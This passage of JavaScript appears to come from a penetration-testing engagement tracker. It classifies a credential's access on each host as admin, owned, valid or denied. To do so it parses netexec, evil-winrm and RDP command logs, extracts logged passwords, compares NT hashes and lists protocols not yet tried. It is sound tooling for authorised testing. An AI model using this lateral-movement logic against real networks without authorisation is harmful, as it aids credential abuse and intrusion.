        for (var ai0 = 0; ai0 < eng.activities.length; ai0++) {
          var act0 = eng.activities[ai0];
          if (!act0) continue;
          var cmdStr0 = String(act0.command || act0.dispatch || '');
          if (cmdStr0.toLowerCase().indexOf(uMatch) < 0) continue;
          var pwRe0 = /(?:^|\s)-p\s+(?:'([^']*)'|"([^"]*)"|(\S+))/g;
          var pm0;
          while ((pm0 = pwRe0.exec(cmdStr0)) !== null) {
            var pwArg0 = pm0[1] != null ? pm0[1] : (pm0[2] != null ? pm0[2] : (pm0[3] || ''));
            if (!pwArg0 || /^(?:<redacted>|\[redacted\]|\{\{password\}\})$/i.test(pwArg0)) continue;
            if (OBOL.facts.ntHashFromCleartext(pwArg0) === credEffNt) {
              _addHcsTok(pwArg0);
              if (OBOL.facts.fingerprint) equivSecFps[OBOL.facts.fingerprint('pw:' + pwArg0)] = 1;
            }
          }
        }
      }
    }
    var hasEquivSecFp = Object.keys(equivSecFps).length > 0;

    function matchesCred(f, isDenialCheck) {
      var v = (f && f.value) || {};
      var fu0 = _normBareUser(v.user || v.username || v.principal || v.identity || '');
      if ((credId || credObj) && v.credentialId) {
        if (equivIds[v.credentialId]) return true;
        if (!v.secretFingerprint && !v.password && !v.nthash && !v.hash) return false;
      }
      if (hasEquivSecFp && v.secretFingerprint) {
        return !!equivSecFps[v.secretFingerprint] && (!userBare || userBare === '__probe__' || !fu0 || fu0 === userBare);
      }
      if (credEffNt && (v.password || v.nthash || v.hash) && OBOL.facts && OBOL.facts.effectiveNtHash) {
        var vEff = OBOL.facts.effectiveNtHash(v);
        if (vEff) return vEff === credEffNt && (!userBare || userBare === '__probe__' || !fu0 || fu0 === userBare);
      }
      if (credFp && v.credentialFingerprint && equivFps[v.credentialFingerprint]) {
        return true;
      }
      if (credPw || credNt) {
        if (v.password && credPw && String(v.password) !== credPw) return false;
        if ((v.nthash || v.hash) && credNt && String(v.nthash || v.hash).toLowerCase() !== credNt) return false;
        if ((credPw && v.password && String(v.password) === credPw)
          || (credNt && (v.nthash || v.hash) && String(v.nthash || v.hash).toLowerCase() === credNt)) {
          return !userBare || !fu0 || fu0 === userBare;
        }
        if (/^(?:su|sudo|local-runas)$/i.test(String(v.service || v.via || v.method || '')) || v.auth_method === 'passwordless') {
          return false;
        }
        if (/^foothold\./.test(String((f && f.kind) || '')) && !v.service && !v.secretFingerprint && !v.credentialId) {
          return false;
        }
      }
      var fu = fu0;
      if (!fu && v.credentialId && eng) {
        var allC2 = _cachedCredentials(eng);
        for (var ci2 = 0; ci2 < allC2.length; ci2++) {
          if (allC2[ci2] && (allC2[ci2].id === v.credentialId || (Array.isArray(allC2[ci2].altIds) && allC2[ci2].altIds.indexOf(v.credentialId) >= 0))) {
            fu = _normBareUser(allC2[ci2].user || '');
            break;
          }
        }
      }
      if (!userBare || userBare === '__probe__') return true;
      if (fu) return fu === userBare;
      return !!(f && f.kind === 'credential.validated' && !v.service && !v.tool && eng && _cachedCredentials(eng).length <= 1);
    }
    var hostIsDc = false, hostHasAdDom = false, hostIsWorkgroupOrLinux = false, hostExplicitWg = false;
    var hostAdDom = '', hostShortNames = {};
    hostShortNames[ip.toLowerCase()] = 1;
    var tObjMeta = ((eng && eng.targets) || []).find(function (t) { return t && (t.ip || t.id) === ip; });
    if (tObjMeta && tObjMeta.hostname) {
      var thn0 = String(tObjMeta.hostname).trim().toLowerCase();
      hostShortNames[thn0] = 1;
      if (thn0.indexOf('.') > 0) hostShortNames[thn0.split('.')[0]] = 1;
    }
    for (var fi = 0; fi < facts.length; fi++) {
      var hf = facts[fi];
      if (!hf || hf.state !== 'supported' || hf.scope !== scope) continue;
      if (/^(?:ad\.domain_controller|ad\.dc_candidate|kerberos\.reachable|port:88)$/.test(hf.kind)) hostIsDc = true;
      if (hf.kind === 'ad.domain_known' || (hf.kind === 'host.domain' && hf.value && String(hf.value.domain || hf.value.name || '').indexOf('.') > 0 && String(hf.value.domain || hf.value.name || '').toLowerCase() !== 'workgroup')) {
        hostHasAdDom = true;
        var hdn = String((hf.value && (hf.value.domain || hf.value.name)) || '').trim().toLowerCase().replace(/\.$/, '');
        if (hdn.indexOf('.') > 0 && hdn !== 'workgroup') hostAdDom = hdn;
      }
      if (hf.kind === 'host.hostname' && hf.value) {
        var fhn0 = String(hf.value.hostname || hf.value.name || '').trim().toLowerCase();
        if (fhn0) {
          hostShortNames[fhn0] = 1;
          if (fhn0.indexOf('.') > 0) hostShortNames[fhn0.split('.')[0]] = 1;
        }
      }
      if (hf.kind === 'host.workgroup' && hf.value && (hf.value.standalone === true || (hf.value.workgroup && String(hf.value.workgroup).indexOf('.') < 0))) {
        hostExplicitWg = true;
        hostIsWorkgroupOrLinux = true;
      }
      if ((hf.kind === 'smb.signing' && hf.value && hf.value.workgroup === true)
        || hf.kind === 'foothold.linux' || hf.kind === 'os.linux'
        || ((hf.kind === 'host.os_family' || hf.kind === 'host.os_hint' || hf.kind === 'host.os') && hf.value && /\b(?:linux|unix|ubuntu|debian|centos|freebsd|openbsd|netbsd)\b/i.test(String(hf.value.family || hf.value.os || '')))) {
        hostIsWorkgroupOrLinux = true;
      }
    }
    var hostAdByMeta = false, hostDcByMeta = false, hostWgByMeta = false;
    if (tObjMeta && !hostExplicitWg) {
      var tMetaRole = String(tObjMeta.role || '').trim().toLowerCase();
      var tMetaDom = String(tObjMeta.domain || '').trim().toLowerCase().replace(/\.$/, '');
      if (tMetaRole === 'dc') { hostDcByMeta = true; hostAdByMeta = true; }
      else if (tMetaRole === 'ad' || (tMetaDom && tMetaDom.indexOf('.') > 0 && tMetaDom !== 'workgroup')) {
        hostAdByMeta = true;
        if (!hostAdDom && tMetaDom.indexOf('.') > 0 && tMetaDom !== 'workgroup') hostAdDom = tMetaDom;
      } else if (tMetaRole === 'standalone') {
        hostWgByMeta = true;
      }
    }
    var hostHasAdMeta = hostHasAdDom || hostAdByMeta;
    var hostIsDcMeta = hostIsDc || hostDcByMeta;
    var hostIsWgOrLinuxMeta = hostIsWorkgroupOrLinux || hostWgByMeta;
    var hostAdShort = hostAdDom ? hostAdDom.split('.')[0] : '';
    var isFromHost = _credMatchesForHost(eng, ip, credObj);
    var isNativeOrBoundToHost = !!(credObj && (isFromHost || credObj.originHost === ip || credObj.scope === scope));
    var canTryLocalSam = !!(credObj && (!credObj.domain || /^(?:administrator|admin)$/i.test(userBare || credObj.user || '') || isFromHost || credObj.accountType === 'local'));
    var canLocalFallback = !!(hostHasAdDom && !hostIsDc && canTryLocalSam && isNativeOrBoundToHost);
    var isExplicitLocalCred = !!(credObj && (credObj.accountType === 'local' || (credObj.forHost && credObj.method !== 'briefing' && credObj.source !== 'briefing' && (!credObj.domain || credObj.inferredDomain))));
    var isExplicitDomainCred = !!(credObj && credObj.domain && !credObj.inferredDomain && !isExplicitLocalCred && hostHasAdDom);
    function _isDomainRealmVal(fVal) {
      var fd = String((fVal && fVal.domain) || '').trim().toLowerCase().replace(/\.$/, '');
      if (!fd || fd === '.' || hostShortNames[fd]) return false;
      return fd.indexOf('.') > 0 || !!(hostAdShort && fd === hostAdShort);
    }
    var hasLocalDenied = false;
    var hasCredFoothold = false;
    var hasCredEnvError = false;
    var latfpDisabled = facts.some(function (lf) {
      return lf && lf.state === 'supported' && lf.scope === scope && lf.kind === 'config.review'
        && lf.value && lf.value.kind === 'uac_token_filter_policy'
        && (lf.value.disabled === true || Number(lf.value.value) === 1);
    });
    for (var i = 0; i < facts.length; i++) {
      var f = facts[i];
      if (!f || f.scope !== scope) continue;
      var k = String(f.kind || '');
      if (f.state === 'supported') {
        if (k === 'objective.root_flag' || /^access\.(?:system|root)$|^credential\.admin$/.test(k)) {
          hostOwned = true;
        } else if (k === 'access.admin') {
          var isUacAdmFact = !!(f.value && ((!latfpDisabled && f.value.uac_filtered === true) || /rdp/i.test(String(f.value.service || f.value.method || ''))));
          if (isUacAdmFact) sawUacFilteredAdmin = true;
          else { sawUnfilteredAdmin = true; hostOwned = true; }
        }
        if (/^access\.(?:admin|system|root)$/.test(k) && matchesCred(f, false)) {
          hasAdmin = true;
          var isUacThis = (k === 'access.admin') && !!(f.value && ((!latfpDisabled && f.value.uac_filtered === true) || /rdp/i.test(String(f.value.service || f.value.method || ''))));
          if (!isUacThis) hasExecutableAdmin = true;
          var admSvc = String((f.value && f.value.service) || '').toLowerCase();
          if (admSvc) { protoAuthed[admSvc] = 1; protoTested[admSvc] = 1; }
        } else if ((k === 'credential.validated' || /^(?:smb|ldap|winrm|rdp|ssh|ftp|mssql|http|wmi)\.authenticated$/.test(k) || /^foothold\.(?:linux|windows)$/.test(k) || (k === 'db.session' && f.value && /mssql/i.test(String(f.value.engine || f.value.service || '')))) && matchesCred(f, false)) {
          var ignoreAuthRealm = !hostIsDc && hostHasAdDom && (
            (isExplicitDomainCred && f.value && f.value.domain && !_isDomainRealmVal(f.value) && String(f.value.domain).toLowerCase() !== String(credObj.domain).toLowerCase().split('.')[0])
            || (isExplicitLocalCred && _isDomainRealmVal(f.value))
          );
          if (!ignoreAuthRealm) {
            if (/^foothold\.(?:linux|windows)$/.test(k)) hasCredFoothold = true;
            var svc0 = String((f.value && f.value.service) || (/\.authenticated$/.test(k) ? k.split('.')[0] : (k === 'db.session' ? 'mssql' : ''))).toLowerCase();
            if (svc0) { protoAuthed[svc0] = 1; protoTested[svc0] = 1; }
            if (f.value && f.value.admin === true) {
              hasAdmin = true;
              if ((latfpDisabled || !f.value.uac_filtered) && svc0 !== 'rdp') { hasExecutableAdmin = true; hostOwned = true; }
            } else {
              hasValid = true;
            }
          }
        } else if (/^blocker\.(?:logon_failure|account_disabled|account_locked|password_expired|account_restricted)$|^credential\.authorization$/.test(k) && matchesCred(f, true)) {
          var ignoreBlkRealm = !hostIsDc && (
            (isExplicitDomainCred && f.value && f.value.domain && String(f.value.domain).indexOf('.') < 0 && String(f.value.domain).toLowerCase() !== String(credObj.domain).toLowerCase().split('.')[0])
            || (isExplicitLocalCred && _isDomainRealmVal(f.value))
          );
          if (!ignoreBlkRealm) {
            var blkSvc = String((f.value && f.value.service) || '').toLowerCase();
            if (blkSvc) { protoDenied[blkSvc] = 1; protoTested[blkSvc] = 1; }
            if (k !== 'credential.authorization') {
              hasDenied = true;
              if (!f.value || !f.value.domain || !_isDomainRealmVal(f.value)) hasLocalDenied = true;
            }
          }
        }
      } else if (f.state === 'refuted' && k === 'credential.validation' && matchesCred(f, true)) {
        var refSvc = String((f.value && f.value.service) || '').toLowerCase();
        var ignoreRefRealm = !hostIsDc && (
          (isExplicitDomainCred && f.value && f.value.domain && String(f.value.domain).indexOf('.') < 0 && String(f.value.domain).toLowerCase() !== String(credObj.domain).toLowerCase().split('.')[0])
          || (isExplicitLocalCred && refSvc !== 'winrm' && refSvc !== 'rdp' && _isDomainRealmVal(f.value))
        );
        if (!ignoreRefRealm) {
          if (refSvc) { protoDenied[refSvc] = 1; protoTested[refSvc] = 1; }
          hasDenied = true;
          if (!f.value || !f.value.domain || !_isDomainRealmVal(f.value)) hasLocalDenied = true;
        }
      }
    }
    if (Array.isArray(eng && eng.activities) && userBare !== '__probe__') {
      var ipLow = ip.toLowerCase();
      var escIp = ip.replace(/\./g, '\\.');
      var failSnippetRe = new RegExp('\\b' + escIp + '\\b[\\s\\S]{0,140}(?:STATUS_LOGON_FAILURE|\\[-\\])', 'i');
      var escUbRe = userBare ? userBare.replace(/[.*+?^${}()|[\]\\]/g, '\\$&') : '';
      var lineFailRe = userBare ? new RegExp('^\\s*(?:SMB|WINRM(?:-SSL)?|LDAPS?|RDP|SSH|MSSQL|FTP|WMI)\\s+' + escIp + '\\b[^\\r\\n]*\\[-\\][^\\r\\n]*(?:\\\\|\\b|\')' + escUbRe + '(?:[:\'\\s]|$)', 'im') : null;
      var lineResForHostUserRe = userBare ? new RegExp('^\\s*(SMB|WINRM(?:-SSL)?|LDAPS?|RDP|SSH|MSSQL|FTP|WMI)\\s+' + escIp + '\\s+\\d+\\s+\\S+\\s+\\[([+-])\\]\\s+([^\\r\\n]*)$', 'gim') : null;
      var rowUserTestRe = userBare ? new RegExp('(?:^|\\\\|\\b|\')' + escUbRe + '(?:[:\'\\s]|$)', 'i') : null;
      for (var ai = 0; ai < eng.activities.length; ai++) {
        var act = eng.activities[ai];
        if (!act) continue;
        var actTgt = act.target || (/^host:/.test(act.scope || '') ? act.scope.slice(5) : '');
        var cmdLow = act._cmdLow !== undefined ? act._cmdLow : (act._cmdLow = String(act.command || act.dispatch || '').toLowerCase());
        var outStr = String(act.output || act.stdout || '');
        var mentionsIp = (actTgt === ip) || cmdLow.indexOf(ipLow) >= 0 || outStr.indexOf(ip) >= 0;
        if (!mentionsIp) continue;
        var outLow = act._outLow !== undefined ? act._outLow : (act._outLow = outStr.toLowerCase());
        if (userBare && cmdLow.indexOf(userBare) < 0 && outLow.indexOf(userBare) < 0) continue;
        if (equivTokens.length && !equivTokens.some(function (t) { return cmdLow.indexOf(t) >= 0 || outLow.indexOf(t) >= 0; })) continue;
        var userCmdSegs = (userBare && /[;\n]|&&/.test(cmdLow))
          ? cmdLow.split(/\s*(?:;|&&|\r?\n)\s*/).filter(function (sg) {
              return sg && sg.indexOf(userBare) >= 0 && (sg.indexOf(ipLow) >= 0 || !/\b\d{1,3}(?:\.\d{1,3}){3}\b/.test(sg));
            })
          : [cmdLow];
        if (!userCmdSegs.length) userCmdSegs = [cmdLow];
        var hasLocalAuthAct = userCmdSegs.some(function (sg) { return /(?:^|\s)--local-auth\b/i.test(sg); });
        var hasDomainAuthAct = userCmdSegs.some(function (sg) { return !/(?:^|\s)--local-auth\b/i.test(sg); });
        var isLocalAuthAct = hasLocalAuthAct && !hasDomainAuthAct;
        if (isExplicitDomainCred && !hasDomainAuthAct) continue;
        var hasLocalSmbOrMssql = userCmdSegs.some(function (sg) { return /(?:^|\s)--local-auth\b/i.test(sg) && /\b(?:nxc|netexec|crackmapexec|cme)\s+(?:smb|mssql)\b/i.test(sg); });
        var hasNonLocalSmbOrMssql = userCmdSegs.some(function (sg) { return !/(?:^|\s)--local-auth\b/i.test(sg) && /\b(?:nxc|netexec|crackmapexec|cme)\s+(?:smb|mssql)\b/i.test(sg); });
        var isNonLocalSmbOrMssql = !!(isExplicitLocalCred && !hostIsDc && !hasLocalSmbOrMssql && hasNonLocalSmbOrMssql);
        var okind = (act.outcome && act.outcome.kind) || act.outcomeKind || '';
        if (okind === 'environment-error' || okind === 'parser-error') {
          hasCredEnvError = true;
        } else if (!isNonLocalSmbOrMssql) {
          var nxcCmdSegs = cmdLow.match(/\b(?:nxc|netexec|crackmapexec|cme)\s+(smb|winrm|rdp|ssh|ftp|mssql|wmi|ldap)\b/gi) || [];
          if (nxcCmdSegs.length === 1 && !/\bevil-winrm|\bxfreerdp3?|\bssh\b/i.test(cmdLow)) {
            var spM0 = /\b(?:nxc|netexec|crackmapexec|cme)\s+(smb|winrm|rdp|ssh|ftp|mssql|wmi|ldap)\b/i.exec(nxcCmdSegs[0]);
            if (spM0) protoTested[spM0[1].toLowerCase()] = 1;
          } else if (nxcCmdSegs.length > 1) {
            userCmdSegs.forEach(function (sg) {
              var pm0 = /\b(?:nxc|netexec|crackmapexec|cme)\s+(smb|winrm|rdp|ssh|ftp|mssql|wmi|ldap)\b/i.exec(sg);
              if (!pm0) return;
              var sgSvc = pm0[1].toLowerCase();
              var sgLoc = /(?:^|\s)--local-auth\b/i.test(sg);
              if (isExplicitDomainCred && sgLoc) return;
              if (isExplicitLocalCred && !hostIsDc && !sgLoc && (sgSvc === 'smb' || sgSvc === 'mssql')) return;
              var outHasSvc = new RegExp('^\\s*' + (sgSvc === 'winrm' ? 'WINRM(?:-SSL)?' : (sgSvc === 'ldap' ? 'LDAPS?' : sgSvc.toUpperCase())) + '\\s+' + escIp + '\\b', 'im').test(outStr);
              if (outHasSvc || okind === 'rejected' || okind === 'authorization-denied' || okind === 'completed-negative') {
                protoTested[sgSvc] = 1;
              }
            });
            if (lineResForHostUserRe && rowUserTestRe) {
              lineResForHostUserRe.lastIndex = 0;
              var lrm;
              while ((lrm = lineResForHostUserRe.exec(outStr)) !== null) {
                if (!rowUserTestRe.test(lrm[3] || '')) continue;
                var lrSvc = lrm[1].toLowerCase().replace(/-ssl$/, '');
                if (lrSvc === 'ldaps') lrSvc = 'ldap';
                protoTested[lrSvc] = 1;
              }
            }
          } else {
            if (/^\s*SMB\s+/im.test(outStr)) protoTested.smb = 1;
            if (/^\s*WINRM(?:-SSL)?\s+/im.test(outStr) || /\bevil-winrm\b/i.test(cmdLow)) protoTested.winrm = 1;
            if (/^\s*RDP\s+/im.test(outStr) || /\bxfreerdp3?\b/i.test(cmdLow)) protoTested.rdp = 1;
            if (/^\s*SSH\s+/im.test(outStr)) protoTested.ssh = 1;
            if (/^\s*FTP\s+/im.test(outStr)) protoTested.ftp = 1;
            if (/^\s*MSSQL\s+/im.test(outStr)) protoTested.mssql = 1;
            if (/^\s*WMI\s+/im.test(outStr)) protoTested.wmi = 1;
          }
        }
        if (!hasAdmin && !hasValid && (!hasDenied || (canLocalFallback && !hasLocalDenied))) {
          if (isExplicitLocalCred && !hostIsDc && !hasLocalAuthAct) continue;
          if (okind === 'rejected' || okind === 'authorization-denied') {
            if (actTgt === ip || failSnippetRe.test(outStr)) {
              hasDenied = true;
              if (hasLocalAuthAct) hasLocalDenied = true;
            }
          } else if (okind === 'completed-negative' && (act.action_id || act.actionId) === 'validate-credential' && actTgt === ip) {
            hasDenied = true;
            if (hasLocalAuthAct) hasLocalDenied = true;
          } else if (lineFailRe && outStr.indexOf(ip) >= 0) {
            if (lineFailRe.test(outStr)) {
              hasDenied = true;
              if (hasLocalAuthAct || isLocalAuthAct) hasLocalDenied = true;
            }
          }
        }
      }
    }
    var manualSelForIp = (eng && OBOL.context && typeof OBOL.context.manualSelectedId === 'function')
      ? OBOL.context.manualSelectedId(eng, ip) : '';
    var globalPinId = (eng && OBOL.context && typeof OBOL.context.pin === 'function')
      ? OBOL.context.pin(eng) : undefined;
    var isManualForTarget = !!(manualSelForIp && credObj && (credObj.id === manualSelForIp || (Array.isArray(credObj.altIds) && credObj.altIds.indexOf(manualSelForIp) >= 0)));
    var isPinnedAcrossTargets = !!(globalPinId !== undefined && credObj && (credObj.id === globalPinId || (Array.isArray(credObj.altIds) && credObj.altIds.indexOf(globalPinId) >= 0)));
    var isManualOrPinnedForTarget = isManualForTarget || isPinnedAcrossTargets;
    var credDomLowEarly = credObj ? String(credObj.domain || '').trim().toLowerCase().replace(/\.$/, '') : '';
    var credDomShortEarly = credDomLowEarly ? credDomLowEarly.split('.')[0] : '';
    var credHasAdFqdn = !!(credDomLowEarly && credDomLowEarly.indexOf('.') > 0 && credDomLowEarly !== 'workgroup');
    var isInferredDomainAdRefuted = !!(!isManualOrPinnedForTarget && credObj && credObj.inferredDomain && credHasAdFqdn && hostHasAdDom && facts.some(function (rf) {
      if (!rf || !rf.value) return false;
      var isDomRej = (rf.state === 'refuted' && rf.kind === 'credential.validation')
        || (rf.state === 'supported' && rf.kind === 'blocker.logon_failure');
      if (!isDomRej) return false;
      if (rf.value.local_auth === true || rf.value.localAuth === true) return false;
      var rDom = String(rf.value.domain || '').trim().toLowerCase().replace(/\.$/, '');
      if (!rDom || (rDom !== credDomLowEarly && rDom !== credDomShortEarly)) return false;
      var rReason = String(rf.value.reason || '').toLowerCase();
      if (rReason && rReason !== 'logon_failure') return false;
      return matchesCred(rf, true);
    }));
    var needsLocalOnly = false;
    if (isInferredDomainAdRefuted && !hasAdmin && !hasValid && !hasDenied && !hasLocalDenied) {
      if (!hostIsDc && canTryLocalSam) {
        needsLocalOnly = true;
      } else {
        hasDenied = true;
      }
    } else if (canLocalFallback && hasDenied && !hasLocalDenied) {
      hasDenied = false;
      needsLocalOnly = true;
    } else if (!hasAdmin && !hasValid && !hasDenied && !hasLocalDenied && hostHasAdDom && !hostIsDc && credObj && credObj.accountType === 'local') {
      needsLocalOnly = true;
    }
    var res;
    var hostOpenForCred = _hostOpenPorts(eng, ip);
    var noAuthSurface = !!(hostOpenForCred && hostOpenForCred.length > 0 && !hostOpenForCred.some(function (p) {
      return p === 445 || p === 139 || p === 5985 || p === 5986 || p === 3389 || p === 1433 || p === 389 || p === 636 || p === 88 || p === 22 || p === 2222 || p === 21 || p === 135;
    }));
    var ntlmOnlyNoSurface = !!(credNt && !credPw && hostOpenForCred && hostOpenForCred.length > 0 && !hostOpenForCred.some(function (p) {
      return p === 445 || p === 139 || p === 5985 || p === 5986 || p === 3389 || p === 1433 || p === 389 || p === 636 || p === 88 || p === 135;
    }));
    var tObjForCred = ((eng && eng.targets) || []).find(function (t) { return t && (t.ip || t.id) === ip; });
    var credOrigin = credObj ? String(credObj.originHost || (credObj.scope && /^host:/.test(credObj.scope) ? credObj.scope.slice(5) : '') || credObj.forHost || '').trim() : '';
    var isForeignCredForStandalone = !isNativeOrBoundToHost && !!(
      (credOrigin && credOrigin !== ip)
      || (credObj && credObj.method !== 'briefing' && credObj.source !== 'briefing' && ((credObj.scope && /^domain:/i.test(credObj.scope)) || (credObj.domain && String(credObj.domain).indexOf('.') > 0)))
    );
    var isCrossHostStandalone = !!(((tObjForCred && tObjForCred.role === 'standalone') || hostIsWgOrLinuxMeta) && !hostHasAdMeta && !hostIsDcMeta && !isManualOrPinnedForTarget && isForeignCredForStandalone && (!credObj || !credObj.forHost || String(credObj.forHost).toLowerCase() !== ip.toLowerCase()));
    var originDsForCred = (credOrigin && credOrigin !== ip) ? _hostDomainStatus(eng, credOrigin) : null;
    var originTargetForCred = (credOrigin && eng && Array.isArray(eng.targets))
      ? eng.targets.find(function (t) { return t && (t.ip || t.id) === credOrigin; })
      : null;
    var originIsLinux = !!(credOrigin && ((originTargetForCred && originTargetForCred.os === 'linux') || facts.some(function (f) {
      return f && f.state === 'supported' && f.scope === ('host:' + credOrigin)
        && (f.kind === 'foothold.linux' || f.kind === 'os.linux'
          || ((f.kind === 'host.os_family' || f.kind === 'host.os_hint' || f.kind === 'host.os') && f.value && /\b(?:linux|unix|ubuntu|debian|centos|freebsd|openbsd|netbsd)\b/i.test(String(f.value.family || f.value.os || ''))));
    })));
    var originIsStandalone = !!(originDsForCred && !originDsForCred.hasAdMeta && !originDsForCred.isDcMeta && (
      originDsForCred.isStandaloneMeta
      || (originTargetForCred && originTargetForCred.role === 'standalone')
      || originIsLinux
    ));
    var isStandaloneLinuxOrigin = !!(originIsLinux && (!originDsForCred || (!originDsForCred.hasAdMeta && !originDsForCred.isDcMeta)));
    var hostIsWinOrAd = !!(hostHasAdMeta || hostIsDcMeta || (tObjForCred && tObjForCred.os === 'windows') || facts.some(function (wf) {
      return wf && wf.state === 'supported' && wf.scope === scope
        && /^(?:os\.windows|foothold\.windows|winrm\.reachable|smb\.reachable|rdp\.reachable|mssql\.reachable|kerberos\.reachable|ldap\.reachable|port:(?:88|135|139|389|445|636|1433|3268|3269|3389|5985|5986))$/.test(wf.kind);
    }));
    var credIsBriefing = !!(credObj && (credObj.method === 'briefing' || credObj.source === 'briefing'));
    var hostHasAdOrSmbSurface = !!(hostHasAdMeta || hostIsDcMeta
      || (hostOpenForCred && hostOpenForCred.some(function (p) { return p === 88 || p === 139 || p === 389 || p === 445 || p === 636 || p === 3268 || p === 3269; }))
      || facts.some(function (sf) {
        return sf && sf.state === 'supported' && sf.scope === scope
          && /^(?:ad\.domain_known|ad\.dc_candidate|ad\.domain_controller|kerberos\.reachable|ldap\.reachable|smb\.reachable)$/.test(sf.kind);
      }));
    var originValidatedInAd = !!(credOrigin && credOrigin !== ip && originDsForCred && (originDsForCred.hasAd || originDsForCred.isDc) && facts.some(function (vf) {
      if (!vf || vf.state !== 'supported' || !vf.value) return false;
      if (vf.scope !== ('host:' + credOrigin) && vf.scope.indexOf('domain:') !== 0) return false;
      if (!/^(?:credential\.validated|(?:smb|ldap|winrm|rdp|mssql|kerberos|wmi)\.authenticated)$/.test(vf.kind || '')) return false;
      return matchesCred(vf, false);
    }));
    var engHasAdDomain = !!(credHasAdFqdn
      || facts.some(function (af) { return af && af.state === 'supported' && /^(?:ad\.domain_known|ad\.dc_candidate|ad\.domain_controller)$/.test(af.kind); })
      || ((eng && eng.targets) || []).some(function (t) { return t && (t.role === 'dc' || t.role === 'ad' || (t.domain && String(t.domain).indexOf('.') > 0)); }));
    var credHasForeignScope = !!(credObj && (
      (credObj.scope && /^host:/i.test(credObj.scope) && credObj.scope !== scope)
      || (credObj.scope && /^domain:/i.test(credObj.scope) && !hostIsDc && !hostHasAdMeta)
    ));
    var credHasForeignDomain = !!(credObj && (credHasAdFqdn || (credObj.domain && String(credObj.domain).toLowerCase() !== 'workgroup')));
    var credHasForeignOrigin = !!(credOrigin && credOrigin !== ip)
      || !!(credObj && Array.isArray(credObj._foreignOrigins) && credObj._foreignOrigins.some(function (oh) { return oh && oh !== ip; }));
    var isUnvalidatedHostOriginNoAd = !!(!isManualOrPinnedForTarget && !isNativeOrBoundToHost && credOrigin && credOrigin !== ip && !credHasAdFqdn && !originValidatedInAd && !hostHasAdOrSmbSurface);
    var isScannedNonAdSiblingWin = !!(!isManualOrPinnedForTarget && !isNativeOrBoundToHost && hostOpenForCred && hostOpenForCred.length > 0 && !hostHasAdOrSmbSurface && engHasAdDomain && (credHasForeignOrigin || credHasForeignScope || credHasForeignDomain));
    var hasDegUnrecoveredScan = !!(hostOpenForCred && hostOpenForCred.length === 0 && facts.some(function (df) {
      return df && df.state === 'supported' && df.scope === scope && df.kind === 'scan.nmap.degraded' && !(df.value && df.value.quickRecovered);
    }));
    var isStandaloneOriginToAd = !!((hostHasAdMeta || hostIsDcMeta) && !isManualOrPinnedForTarget && !isNativeOrBoundToHost && !credIsBriefing && !credHasAdFqdn && originIsStandalone && (!credObj || !credObj.forHost || String(credObj.forHost).toLowerCase() !== ip.toLowerCase()));
    var isLinuxOriginToWinOrAd = !!(isStandaloneLinuxOrigin && hostIsWinOrAd && !isManualOrPinnedForTarget && !isNativeOrBoundToHost && !credIsBriefing && !credHasAdFqdn && (!credObj || !credObj.forHost || String(credObj.forHost).toLowerCase() !== ip.toLowerCase()));
    var isLocalSamToDc = !!(hostIsDc && !isManualOrPinnedForTarget && !isNativeOrBoundToHost && !credHasAdFqdn && credObj && credObj.accountType === 'local');
    var hasOtherSubnetScanned = !!(hostOpenForCred && hostOpenForCred.length === 0 && _isUnreachedPivotHost(eng, ip));
    var credHasPw = !!credPw || (!credNt && (!credObj || credObj.secretType !== 'NTHASH'));
    var credHasInteractiveShell = !!(hasCredFoothold || protoAuthed.ssh || protoAuthed.rdp || (protoAuthed.winrm && (!sawUacFilteredAdmin || !(hostOpenForCred && hostOpenForCred.indexOf(3389) >= 0 && !protoTested.rdp))));
    var untestedProtocols = [];
    if (userBare && userBare !== '__probe__' && !hasExecutableAdmin && !hostOwned && !credHasInteractiveShell && !isCrossHostStandalone && !isUnvalidatedHostOriginNoAd && !isScannedNonAdSiblingWin && !hasDegUnrecoveredScan && !isStandaloneOriginToAd && !isLinuxOriginToWinOrAd && !isLocalSamToDc && !noAuthSurface && !ntlmOnlyNoSurface) {
      if (!hostOpenForCred || !hostOpenForCred.length) {
        if (!hasValid && !hasAdmin && !hasDenied) untestedProtocols.push('smb');
      } else {
        var hasSmbOpen = hostOpenForCred.indexOf(445) >= 0 || hostOpenForCred.indexOf(139) >= 0;
        var hasWmiOpen = !hasSmbOpen && hostOpenForCred.indexOf(135) >= 0;
        var hasWinrmOpen = hostOpenForCred.indexOf(5985) >= 0 || hostOpenForCred.indexOf(5986) >= 0;
        var hasRdpOpen = hostOpenForCred.indexOf(3389) >= 0;
        var sshPortOpen = _findSshPort(eng, ip, hostOpenForCred);
        var hasMssqlOpen = hostOpenForCred.indexOf(1433) >= 0;
        var hasFtpOpen = hostOpenForCred.indexOf(21) >= 0;
        if (hasSmbOpen && !protoTested.smb && !protoAuthed.smb) untestedProtocols.push('smb');
        if (hasWmiOpen && !protoTested.wmi && !protoAuthed.wmi) untestedProtocols.push('wmi');
        if (hasWinrmOpen && !protoTested.winrm && !protoAuthed.winrm) untestedProtocols.push('winrm');
        if (hasRdpOpen && !protoTested.rdp && !protoAuthed.rdp) untestedProtocols.push('rdp');
        if (sshPortOpen && credHasPw && !protoTested.ssh && !protoAuthed.ssh) untestedProtocols.push('ssh');
        if (hasMssqlOpen && !protoTested.mssql && !protoAuthed.mssql) untestedProtocols.push('mssql');
        if (hasFtpOpen && credHasPw && !protoTested.ftp && !protoAuthed.ftp && !protoAuthed.ssh && !protoAuthed.winrm && !protoAuthed.rdp) untestedProtocols.push('ftp');
      }
    }
    if (hasExecutableAdmin || (userBare !== '__probe__' && hasAdmin && !sawUacFilteredAdmin && !untestedProtocols.length)) {
      res = { state: 'admin', badge: 'Admin', tone: 'admin', needsSweep: false, untestedProtocols: [] };
    } else if (hostOwned) {
      res = { state: 'owned', badge: 'Owned', tone: 'admin', needsSweep: false, untestedProtocols: [] };
    } else if (hasAdmin) {
      res = (untestedProtocols.length || userBare === '__probe__')
        ? { state: 'uac-admin', badge: 'Admin (UAC)', tone: 'valid', needsSweep: true, untestedProtocols: untestedProtocols }
        : { state: 'admin', badge: 'Admin (UAC)', tone: 'admin', needsSweep: false, untestedProtocols: [] };
    } else if (hasValid) {
      res = untestedProtocols.length
        ? { state: 'valid', badge: 'Valid (' + untestedProtocols.length + ' open)', tone: 'valid', needsSweep: true, untestedProtocols: untestedProtocols }
        : { state: 'valid', badge: 'Valid', tone: 'valid', needsSweep: false, untestedProtocols: [] };
    } else if (hasDenied && !(hasCredEnvError && untestedProtocols.length)) {
      res = { state: 'denied', badge: 'Denied', tone: 'denied', needsSweep: false, untestedProtocols: [] };
